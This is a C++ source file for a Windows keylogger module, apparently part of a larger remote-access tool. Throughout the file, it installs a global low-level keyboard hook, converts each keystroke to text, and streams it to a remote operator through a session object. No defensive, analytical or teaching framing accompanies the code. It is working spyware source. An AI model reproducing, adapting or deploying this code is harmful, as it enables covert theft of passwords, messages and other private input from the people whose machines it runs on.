#include "modules/keylogger.hpp"
#include "core/session.hpp"

KeyLogger* KeyLogger::m_instance = nullptr;

KeyLogger::KeyLogger(Session* session) : 
    m_session(session), m_running(true), m_hook(nullptr) { m_instance = this; }
KeyLogger::~KeyLogger() { 
    m_instance = nullptr; 
    stop("", {});
}

void KeyLogger::start(const std::string& sub_action, const std::vector<std::string>& args) {
    m_running  = true;
    m_hook = SetWindowsHookEx(WH_KEYBOARD_LL, keyboard_proc, NULL, 0);
    MSG msg;
    while (m_running) {
        while (PeekMessage(&msg, NULL, 0, 0, PM_REMOVE)) {
            TranslateMessage(&msg);
            DispatchMessage(&msg);
        }
    }
}
void KeyLogger::stop(const std::string& sub_action, const std::vector<std::string>& args) {
    m_running = false;
}
void KeyLogger::run(const std::string& sub_action, const std::vector<std::string>& args) {}

// -------------------------------- PRIVATE METHODS --------------------------------

void KeyLogger::log_keystroke(int key) {
    std::string tmp;
    if (key == VK_BACK) 														    tmp = "[BACKSPACE]";
        else if (key == VK_RETURN) 													tmp = "[ENTER]";
        else if (key == VK_SPACE) 													tmp = "[SPACE]";
        else if (key == VK_TAB)														tmp = "[TAB]";
        else if (key == VK_SHIFT || key == VK_LSHIFT || key == VK_RSHIFT) 			tmp = "[SHIFT]";
        else if (key == VK_CONTROL || key == VK_LCONTROL || key == VK_RCONTROL)		tmp = "[CTRL]";
        else if (key == VK_MENU || key == VK_LMENU || key == VK_RMENU)				tmp = "[ALT]";
        else if (key == VK_ESCAPE) 													tmp = "[ESC]";
        else if (key == VK_OEM_PERIOD)												tmp = ".";
        else if (key >= 'A' && key <= 'Z') 											tmp = char(key);
        else if (key >= '0' && key <= '9') 											tmp = char(key);
        else																		tmp = "[" + std::to_string(key) + "]";
    
    m_instance->m_session->send_text((uint8_t*)tmp.c_str(), tmp.size());
}
LRESULT CALLBACK KeyLogger::keyboard_proc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (m_instance && nCode >= 0 && wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT* pKeyboard = (KBDLLHOOKSTRUCT*)lParam;
        int key = pKeyboard->vkCode;
        m_instance->log_keystroke(key);
    }
    return CallNextHookEx(NULL, nCode, wParam, lParam);
}